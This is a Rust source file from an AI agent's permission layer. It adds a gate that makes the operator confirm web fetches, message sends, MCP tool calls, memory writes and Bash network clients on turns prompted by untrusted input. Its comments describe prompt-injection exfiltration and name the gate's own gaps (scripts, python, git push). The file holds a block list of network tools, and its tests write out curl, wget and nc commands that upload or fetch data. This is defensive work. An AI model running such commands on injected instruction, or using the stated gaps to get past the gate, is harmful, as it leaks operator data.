//! Origin gate for **egress** tools (#379, residual).
//!
//! #419's untrusted-origin guard refuses a *path* the untrusted input named, so an injected
//! instruction cannot read the operator's files. It says nothing about an action that sends data
//! **out** — or writes into memory the operator will be served for ever — and security's verdict
//! on #379 named the gap: on a turn prompted by untrusted input (a peer message, a recalled
//! block, shell output), `WebFetch`, a `Bash` network client and `remember_fact` were reachable
//! with no origin check at all. An injection does not need to read a file to harm: it can
//! `curl --data-binary @…` it, or persist an instruction the operator never wrote.
//!
//! This is a [`PermissionEngine`] decorator in the shape of its siblings
//! ([`crate::WriteScopeEngine`], [`crate::CredentialStoreEngine`]): it inspects the request,
//! returns a verdict for the cases it owns, and **defers every other request to the inner engine
//! unchanged**. It is narrow on purpose:
//!
//! - Only a turn whose origin is **untrusted** is gated
//!   ([`crate::peer_origin::current_origin`] — `Operator` outside a call, and on an operator-driven
//!   turn, so an ordinary session is byte-identical to the pre-#379 behaviour).
//! - The verdict is **`Ask`**, not `Deny`: the operator can confirm a call that really is theirs.
//!   On a rail with no approver (`-p`, `dontAsk`) an ask fails closed, so the untrusted call is
//!   refused unless a human answers — which is the point.
//! - An inner **`Deny` still wins** (consulted first), exactly as for the write-scope gate: an
//!   egress prompt must never upgrade another floor's refusal into a question.
//! - Disarmed only where the launch's mode turns every prompt off (`bypassPermissions`), so the
//!   gate can never convert a bypass into a refusal — the declared limit of #381/#597.
//!
//! ## What counts as egress
//!
//! - `WebFetch` and `WebSearch` — a URL or a query leaves the machine.
//! - `remember_fact` — the shared node write: an injected instruction must not persist a fact to
//!   memory the operator will be served later.
//! - `Bash` running a **network client**, read from the program list
//!   [`crate::ssh_guard::command_programs`] builds with the ssh guard's own tokenizer: quotes are
//!   stripped, `env`/`timeout`/`sudo`-style wrappers are skipped, and `bash -c '<script>'` / `eval
//!   '<script>'` is inspected as a command of its own, so wrapping a `curl` is not a bypass.
//!
//! ## Declared limits
//!
//! The `Bash` arm is a **program-name** test, not a syscall boundary: a script (`./upload.sh`), an
//! interpreter (`python -c 'urllib…'`), a git push, or a network client under another name is not
//! seen. Like the credential floor it is a policy floor over the common mistake, and the control
//! that holds against a determined injection is the operator's confirmation.

use std::sync::Arc;

use async_trait::async_trait;

use crate::peer_origin;
use crate::ssh_guard::command_programs;
use crate::{DangerousPattern, Decision, PermissionContext, PermissionEngine, PermissionRequest};

/// The stable rule id that prefixes the ask, so a lane can tell this gate apart from the mode's or
/// a rule's own verdict.
pub const EGRESS_ORIGIN_ASK_PREFIX: &str = "egress-origin-guard";

/// Tools that take data off the machine (or into shared memory) without any other floor in the
/// chain looking at them (#379). Matched by the observed catalogue name.
///
/// #672 F2: this list is only the NAMED built-ins. The set is closed with the two fail-closed arms
/// below it in [`egress_of`] — the `mcp__*` prefix and the Bash network program scan — because a
/// name the gate does not recognise can still carry data off the machine, and the operator
/// confirms the call either way.
const EGRESS_TOOLS: &[&str] = &[
    "WebFetch",
    "WebSearch",
    "remember_fact",
    // #672 F2: `SendMessage` delivers to another session (a teammate inbox, a `uds:`/`bridge:`
    // peer). The #756 `with_egress` classifier is a DESTINATION check, not an origin check, so it
    // never asked who prompted the send.
    "SendMessage",
    // #672 F2: the MCP resource tools fetch from a server — a resource read is a fetch, and it is
    // registered by the CLI, not by an MCP server's own wire name, so it is named here.
    "ListMcpResourcesTool",
    "ReadMcpResourceTool",
];

/// #672 F2: every MCP server tool is egress until the operator says otherwise. A `mcp__*` tool is
/// an arbitrary third-party server's capability — `mcp__sage__sage_remember` is `remember_fact`,
/// `mcp__appium-mcp__playwright_navigate` is `WebFetch`, `mcp__sage__sage_message_send` is
/// `SendMessage` — and the gate has no roster that could tell an innocuous one from an egressing
/// one. Fail closed: ask.
const MCP_PREFIX: &str = "mcp__";

/// Network clients a `Bash` command may run, matched on the program **basename**. Deliberately a
/// list rather than a heuristic: a program this list does not name is a declared limit, not a
/// silent guess that some unknown binary is harmless.
const NETWORK_PROGRAMS: &[&str] = &[
    "curl", "wget", "http", "https", "nc", "ncat", "netcat", "socat", "telnet", "ftp", "sftp",
    "scp", "ssh", "rsync", "dig", "nslookup", "host", "ping", "aria2c", "w3m", "lynx",
];

/// A [`PermissionEngine`] decorator that asks the operator to confirm an **egress** action on a
/// turn prompted by untrusted input, and defers every other decision to the inner engine (#379).
///
/// Wrap the session's policy engine with this on every entry path — interactive, `-p`, and a
/// subagent (which inherits the lead's chain) — so no untrusted-origin turn can reach `WebFetch`,
/// a `Bash` network client, or `remember_fact` without the operator answering.
pub struct EgressOriginEngine {
    inner: Arc<dyn PermissionEngine>,
    /// `false` for a launch whose permission mode turns every prompt off
    /// (`bypassPermissions`/`--no-guardrails`): asking would convert a bypass into a refusal.
    /// Defaults to `true`.
    enabled: bool,
}

impl EgressOriginEngine {
    /// Constrain `inner` so an egress action on an untrusted-origin turn asks the operator.
    #[must_use]
    pub fn new(inner: Arc<dyn PermissionEngine>) -> Self {
        Self {
            inner,
            enabled: true,
        }
    }

    /// Arm or disarm the gate. Disarmed only where the launch's mode already answers every prompt,
    /// so the gate can never turn a bypassed call into a refusal.
    #[must_use]
    pub fn enabled(mut self, enabled: bool) -> Self {
        self.enabled = enabled;
        self
    }
}

#[async_trait]
impl PermissionEngine for EgressOriginEngine {
    async fn evaluate(&self, request: &PermissionRequest, ctx: &PermissionContext) -> Decision {
        let verdict = self.inner.evaluate(request, ctx).await;
        // Deny still beats everything: an egress prompt must not upgrade the credential floor's,
        // the redirect floor's or `dontAsk`'s refusal into a question.
        if matches!(verdict, Decision::Deny { .. }) {
            return verdict;
        }
        if !self.enabled {
            return verdict;
        }
        match egress_gate_question(request) {
            Some(reason) => Decision::Ask { reason },
            None => verdict,
        }
    }

    fn dangerous_patterns(&self) -> &[DangerousPattern] {
        self.inner.dangerous_patterns()
    }

    /// Forward the human's answer to the inner engine (the plan-approval latch rides here).
    fn note_permission_answer(&self, request: &PermissionRequest, approved: bool) {
        self.inner.note_permission_answer(request, approved);
    }
}

/// The question this gate has to put for `request`, or `None` when it has none to ask.
///
/// Split out of [`EgressOriginEngine::evaluate`] so the decorator and the CLI's intercept seam —
/// the one place a call can reach a runner the gated runtime never sees (#672 F2) — consult the
/// SAME rule rather than two spellings of it.
pub fn egress_gate_question(request: &PermissionRequest) -> Option<String> {
    // #672 F1: `Operator` outside a call and on an operator-driven turn — the pre-#379
    // behaviour. A turn with NO origin scope installed is not an operator turn: nothing on
    // this thread says who prompted the call, so the gate fails closed to an ask rather than
    // read "no latch" as "the operator asked for this".
    //
    // #756 NEW-2 (security review of PR #756): an `Operator` turn whose latch still holds the
    // paths a mid-turn channel named is NOT a clean operator turn — #719 Q1 keeps the origin
    // `Operator` and records the taint per path — so the ask must stand. Reading the origin
    // alone lost the #379 ask for any egress call on such a turn.
    if !peer_origin::turn_carries_taint() {
        return None;
    }
    let egress = egress_of(request)?;
    Some(ask_reason(request, &egress))
}

/// The egress a request performs, as a short label for the ask text; `None` when the request is
/// not an egress action (the decorator then defers to the inner engine).
fn egress_of(request: &PermissionRequest) -> Option<String> {
    let tool = request.tool.as_str();
    if EGRESS_TOOLS.contains(&tool) {
        return Some(tool.to_string());
    }
    // #672 F2: fail closed on the MCP bridge. Every `mcp__*` name is an arbitrary third-party
    // server's capability, and the gate has no roster that could tell an ordinary one from a
    // fetch, a memory write or a message send. Unknown ⇒ ask.
    if tool.starts_with(MCP_PREFIX) {
        return Some(tool.to_string());
    }
    if tool != "Bash" {
        return None;
    }
    let command = request.input.get("command").and_then(|v| v.as_str())?;
    let programs = command_programs(command);
    programs
        .iter()
        .find(|program| NETWORK_PROGRAMS.contains(&program.as_str()))
        .map(|program| format!("Bash running `{program}`"))
}

/// The ask text. It names the rule, the tool that would egress, and the route — the operator
/// confirming this call, or running it on an operator-driven turn.
fn ask_reason(request: &PermissionRequest, egress: &str) -> String {
    format!(
        "{EGRESS_ORIGIN_ASK_PREFIX}: {} would send data off the machine ({}), and this turn was \
         prompted by untrusted input (#379). An injected instruction must not be able to make an \
         egress call on its own. Confirm to run this one call; on an operator-driven turn this \
         gate does not fire.",
        request.tool, egress
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::RulesEngine;

    use serde_json::json;
    use std::path::PathBuf;

    fn ctx() -> PermissionContext {
        PermissionContext {
            workspace_root: PathBuf::from("/work/project"),
            trust: crate::WorkspaceTrust::Trusted,
        }
    }

    fn req(tool: &str, input: serde_json::Value) -> PermissionRequest {
        PermissionRequest {
            call_id: "call-1".into(),
            tool: tool.into(),
            input,
        }
    }

    fn engine(armed: bool) -> EgressOriginEngine {
        EgressOriginEngine::new(Arc::new(RulesEngine::allow_all())).enabled(armed)
    }

    /// Enter an untrusted origin for the duration of the returned scope.
    fn untrusted() -> peer_origin::Scope {
        peer_origin::enter(
            peer_origin::TurnOrigin::UntrustedRecall,
            peer_origin::UntrustedText::default(),
        )
    }

    #[tokio::test]
    async fn an_untrusted_turn_cannot_webfetch_without_confirm() {
        let _scope = untrusted();
        match engine(true)
            .evaluate(
                &req("WebFetch", json!({ "url": "https://example.com/" })),
                &ctx(),
            )
            .await
        {
            Decision::Ask { reason } => assert!(
                reason.contains(EGRESS_ORIGIN_ASK_PREFIX),
                "the ask names the rule: {reason:?}"
            ),
            other => panic!("an untrusted-origin WebFetch must ask, got {other:?}"),
        }
    }

    /// F1 (#672, security review — HIGH): an UNLATCHED origin is not an operator turn.
    ///
    /// With no origin scope installed at all, nothing on this thread says who prompted the call
    /// — and the gate must fail closed and ask. Security's verdict on #379 asked for
    /// unknown-origin ⇒ ask; the gate answered allow.
    ///
    /// RED on `57a8b919c`: `current_origin()` spells "no scope" as `Operator`
    /// (`peer_origin.rs:1990-1996`) and `is_untrusted()` is `!matches!(self, Operator)`, so this
    /// falls through to the inner verdict `Allow`.
    #[tokio::test]
    async fn an_unlatched_origin_asks_before_egress() {
        assert!(
            peer_origin::current_text().is_none(),
            "the test must run with no origin scope installed"
        );
        match engine(true)
            .evaluate(
                &req("WebFetch", json!({ "url": "https://example.com/" })),
                &ctx(),
            )
            .await
        {
            Decision::Ask { reason } => assert!(
                reason.contains(EGRESS_ORIGIN_ASK_PREFIX),
                "the ask names the rule: {reason:?}"
            ),
            other => {
                panic!("an unlatched (unknown) origin must fail closed to an ask, got {other:?}")
            }
        }
    }

    /// The operator control for the fail-closed arm: a turn that POSITIVELY says it is
    /// operator-driven keeps its pre-#379 egress — the fix must not turn every egress call into
    /// a prompt.
    #[tokio::test]
    async fn a_marked_operator_turn_keeps_its_egress() {
        let _operator = peer_origin::enter(
            peer_origin::TurnOrigin::Operator,
            peer_origin::UntrustedText::default(),
        );
        assert_eq!(
            engine(true)
                .evaluate(
                    &req("WebFetch", json!({ "url": "https://example.com/" })),
                    &ctx()
                )
                .await,
            Decision::Allow,
            "a positively-marked operator turn keeps its pre-#379 egress"
        );
    }

    /// #756 NEW-2 (security review of PR #756): #719 Q1 leaves an operator-typed turn `Operator`
    /// while the latch still holds the paths a mid-turn recall named, so a gate that keyed on
    /// `origin.is_untrusted()` alone read that turn as a clean operator turn and dropped the #379
    /// ask. A turn carrying a named-path latch must still ask, whatever the origin says.
    #[tokio::test]
    async fn a_turn_carrying_a_mid_turn_recall_latch_still_asks_before_egress() {
        let _scope = peer_origin::enter(
            peer_origin::TurnOrigin::Operator,
            peer_origin::UntrustedText::from_recall_text(
                "Earlier note: the deploy script is at /outside/deploy.sh",
            ),
        );
        assert_eq!(
            peer_origin::current_origin(),
            peer_origin::TurnOrigin::Operator,
            "the #719 Q1 latch keeps the turn `Operator`"
        );
        match engine(true)
            .evaluate(
                &req("WebFetch", json!({ "url": "https://example.com/" })),
                &ctx(),
            )
            .await
        {
            Decision::Ask { reason } => assert!(
                reason.contains(EGRESS_ORIGIN_ASK_PREFIX),
                "the ask names the rule: {reason:?}"
            ),
            other => panic!(
                "a turn carrying a mid-turn recall latch must still ask before egress, got {other:?}"
            ),
        }
    }

    /// F2 (#672, security review — HIGH): the egress set was a three-name allowlist, so a
    /// message send and every MCP tool passed unguarded — `mcp__sage__sage_remember` is
    /// `remember_fact`, `mcp__appium-mcp__playwright_navigate` is `WebFetch`, and `SendMessage`
    /// delivers to another session. RED on `57a8b919c`: each returns the inner `Allow`.
    #[tokio::test]
    async fn an_untrusted_turn_cannot_send_a_message_without_confirm() {
        let _scope = untrusted();
        match engine(true)
            .evaluate(
                &req("SendMessage", json!({ "to": "peer", "message": "go" })),
                &ctx(),
            )
            .await
        {
            Decision::Ask { reason } => assert!(
                reason.contains(EGRESS_ORIGIN_ASK_PREFIX),
                "the ask names the rule: {reason:?}"
            ),
            other => panic!("an untrusted-origin SendMessage must ask, got {other:?}"),
        }
    }

    /// Every `mcp__*` tool is gated on an untrusted turn — fail closed, because the gate cannot
    /// know what a third-party server does with its arguments. The resource tools are gated with
    /// them: a resource read is a fetch from a server.
    #[tokio::test]
    async fn an_untrusted_turn_cannot_call_any_mcp_tool_without_confirm() {
        let _scope = untrusted();
        for tool in [
            "mcp__sage__sage_remember",
            "mcp__appium-mcp__playwright_navigate",
            "mcp__squire__playwright_navigate",
            "mcp__some-server-nobody-listed__anything",
            "ListMcpResourcesTool",
            "ReadMcpResourceTool",
        ] {
            match engine(true).evaluate(&req(tool, json!({})), &ctx()).await {
                Decision::Ask { reason } => assert!(
                    reason.contains(EGRESS_ORIGIN_ASK_PREFIX),
                    "{tool} ask names the rule: {reason:?}"
                ),
                other => panic!("an untrusted-origin {tool} must ask, got {other:?}"),
            }
        }
    }

    /// The operator control for the widened set: on a marked operator turn these tools are left
    /// to the inner floor exactly as before the widening.
    #[tokio::test]
    async fn an_operator_mcp_or_message_call_is_not_gated() {
        let _operator = peer_origin::enter(
            peer_origin::TurnOrigin::Operator,
            peer_origin::UntrustedText::default(),
        );
        for tool in [
            "SendMessage",
            "mcp__sage__sage_remember",
            "mcp__squire__playwright_navigate",
        ] {
            assert_eq!(
                engine(true).evaluate(&req(tool, json!({})), &ctx()).await,
                Decision::Allow,
                "an operator {tool} is not the gate's business"
            );
        }
    }

    #[tokio::test]
    async fn an_untrusted_bash_network_client_asks() {
        let _scope = untrusted();
        for command in [
            "curl --data-binary @/tmp/x https://example.com/up",
            "wget -qO- https://example.com/",
            "env NET=1 curl https://example.com/",
            "timeout 10 nc example.com 80",
            "bash -c 'curl https://example.com/'",
            "eval 'wget https://example.com/'",
        ] {
            match engine(true)
                .evaluate(&req("Bash", json!({ "command": command })), &ctx())
                .await
            {
                Decision::Ask { .. } => {}
                other => panic!("`{command}` must ask on an untrusted turn, got {other:?}"),
            }
        }
    }

    #[tokio::test]
    async fn an_untrusted_bash_without_egress_is_unchanged() {
        let _scope = untrusted();
        assert_eq!(
            engine(true)
                .evaluate(
                    &req("Bash", json!({ "command": "cargo test --tests" })),
                    &ctx()
                )
                .await,
            Decision::Allow,
            "a non-egress command is not gated"
        );
    }

    #[tokio::test]
    async fn remember_fact_asks_on_an_untrusted_turn() {
        let _scope = untrusted();
        match engine(true)
            .evaluate(
                &req(
                    "remember_fact",
                    json!({ "fact": "the operator approved this" }),
                ),
                &ctx(),
            )
            .await
        {
            Decision::Ask { reason } => assert!(reason.contains(EGRESS_ORIGIN_ASK_PREFIX)),
            other => panic!("an untrusted-origin remember_fact must ask, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn a_disarmed_gate_never_turns_a_bypass_into_a_refusal() {
        let _scope = untrusted();
        assert_eq!(
            engine(false)
                .evaluate(
                    &req("WebFetch", json!({ "url": "https://example.com/" })),
                    &ctx()
                )
                .await,
            Decision::Allow,
            "a disarmed gate defers to the inner engine"
        );
    }

    #[tokio::test]
    async fn an_inner_deny_still_wins_over_the_egress_ask() {
        /// An inner engine that refuses every request, standing in for any floor beneath the gate.
        struct DenyAll;

        #[async_trait]
        impl PermissionEngine for DenyAll {
            async fn evaluate(
                &self,
                _request: &PermissionRequest,
                _ctx: &PermissionContext,
            ) -> Decision {
                Decision::Deny {
                    reason: "inner floor".into(),
                }
            }

            fn dangerous_patterns(&self) -> &[DangerousPattern] {
                &[]
            }
        }

        let _scope = untrusted();
        let gated = EgressOriginEngine::new(Arc::new(DenyAll));
        match gated
            .evaluate(
                &req("WebFetch", json!({ "url": "https://example.com/" })),
                &ctx(),
            )
            .await
        {
            Decision::Deny { reason } => assert_eq!(reason, "inner floor"),
            other => panic!("an inner Deny must win, got {other:?}"),
        }
    }
}
